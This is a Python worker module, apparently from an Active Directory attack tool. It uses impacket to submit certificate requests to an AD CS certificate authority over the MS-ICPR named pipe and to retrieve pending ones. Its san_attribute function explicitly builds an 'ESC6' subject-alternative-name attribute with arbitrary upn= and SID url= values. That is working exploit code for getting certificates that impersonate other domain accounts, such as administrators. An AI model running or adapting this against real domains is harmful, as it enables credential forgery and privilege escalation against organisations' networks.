from __future__ import annotations

import json
import logging
import sys
from collections.abc import Callable
from contextlib import suppress
from typing import Any

from impacket.dcerpc.v5 import icpr
from impacket.dcerpc.v5.dtypes import NULL

from ce2t.models.certificate import Disposition
from ce2t.transport.rpc_worker import error_text, smb_rpc

CERT_PIPE = r"\cert"
# certsrv CR_DISP_* request dispositions.
DISPOSITIONS = {
    2: Disposition.DENIED,
    3: Disposition.ISSUED,
    5: Disposition.PENDING,
}


def request_certificate(payload: dict[str, Any]) -> dict[str, Any]:
    dce = None
    try:
        _, dce = smb_rpc(payload, CERT_PIPE)
        dce.connect()
        dce.bind(icpr.MSRPC_UUID_ICPR)
        request = icpr.CertServerRequest()
        request["dwFlags"] = 0
        request["pwszAuthority"] = icpr.checkNullString(payload["ca_name"])
        request["pdwRequestId"] = 0
        request["pctbAttribs"] = blob(
            icpr.checkNullString(attributes(payload)).encode("utf-16le")
        )
        request["pctbRequest"] = blob(bytes.fromhex(payload["csr"]))
        return outcome(dce.request(request))
    except Exception as exc:
        return failure(error_text("Certificate enrollment", exc))
    finally:
        if dce is not None:
            with suppress(Exception):
                dce.disconnect()


def attributes(payload: dict[str, Any]) -> str:
    """Newline-separated request attributes, shared by MS-ICPR and MS-WCCE."""
    values = [f"CertificateTemplate:{payload['template']}"]
    san = san_attribute(payload)
    if san:
        values.append(san)
    return "\n".join(values)


def san_attribute(payload: dict[str, Any]) -> str:
    """Build the ESC6 SAN attribute from upn= and url= pairs joined by '&'.

    Values must already be validated to exclude '&'.
    """
    if payload.get("san_channel", "both") not in ("attribute", "both"):
        return ""
    parts = []
    if payload.get("upn"):
        parts.append(f"upn={payload['upn']}")
    if payload.get("sid_uri"):
        parts.append(f"url={payload['sid_uri']}")
    return "san:" + "&".join(parts) if parts else ""


def outcome(response: Any) -> dict[str, Any]:
    """Map a CertServerRequest or ICertRequestD::Request reply; both name the fields alike."""
    certificate = b"".join(response["pctbEncodedCert"]["pb"])
    code = int(response["pdwDisposition"])
    return {
        "disposition": DISPOSITIONS.get(code, Disposition.FAILED).value,
        "code": code,
        "request_id": int(response["pdwRequestId"]),
        "message": _text(response["pctbDispositionMessage"]),
        "certificate": certificate.hex() if certificate else None,
        "errors": [],
    }


def failure(error: str) -> dict[str, Any]:
    return {
        "disposition": Disposition.FAILED.value,
        "request_id": 0,
        "message": "",
        "certificate": None,
        "errors": [error],
    }


def blob(data: bytes) -> Any:
    value = icpr.CERTTRANSBLOB()
    value["cb"] = len(data)
    value["pb"] = data
    return value


def empty_blob() -> Any:
    """A zero-length blob with a NULL pointer; a present-but-empty buffer the CA would try
    to parse as a request, so retrieval needs the pointer itself to be NULL."""
    value = icpr.CERTTRANSBLOB()
    value["cb"] = 0
    value["pb"] = NULL
    return value


def _text(value: Any) -> str:
    try:
        return b"".join(value["pb"]).decode("utf-16le").rstrip("\x00")
    except (UnicodeDecodeError, TypeError, KeyError):
        return ""


def run(enroll: Callable[[dict[str, Any]], dict[str, Any]]) -> None:
    """Worker entry point: JSON payload on stdin, redacted outcome JSON on stdout."""
    logging.disable(logging.CRITICAL)
    try:
        print(json.dumps(enroll(json.load(sys.stdin))))
    except Exception:
        print(json.dumps(failure("Certificate enrollment worker failed")))


def retrieve_certificate(payload: dict[str, Any]) -> dict[str, Any]:
    """Poll an already-submitted request by id; the CA returns the certificate once issued."""
    dce = None
    try:
        _, dce = smb_rpc(payload, CERT_PIPE)
        dce.connect()
        dce.bind(icpr.MSRPC_UUID_ICPR)
        request = icpr.CertServerRequest()
        request["dwFlags"] = 0
        request["pwszAuthority"] = icpr.checkNullString(payload["ca_name"])
        # A non-zero request id with no request body retrieves that pending request.
        request["pdwRequestId"] = int(payload["request_id"])
        request["pctbAttribs"] = empty_blob()
        request["pctbRequest"] = empty_blob()
        return outcome(dce.request(request))
    except Exception as exc:
        return failure(error_text("Certificate retrieval", exc))
    finally:
        if dce is not None:
            with suppress(Exception):
                dce.disconnect()


def dispatch(payload: dict[str, Any]) -> dict[str, Any]:
    """Route to request or retrieve by the payload's operation (request by default)."""
    if payload.get("operation") == "retrieve":
        return retrieve_certificate(payload)
    return request_certificate(payload)


if __name__ == "__main__":
    run(dispatch)
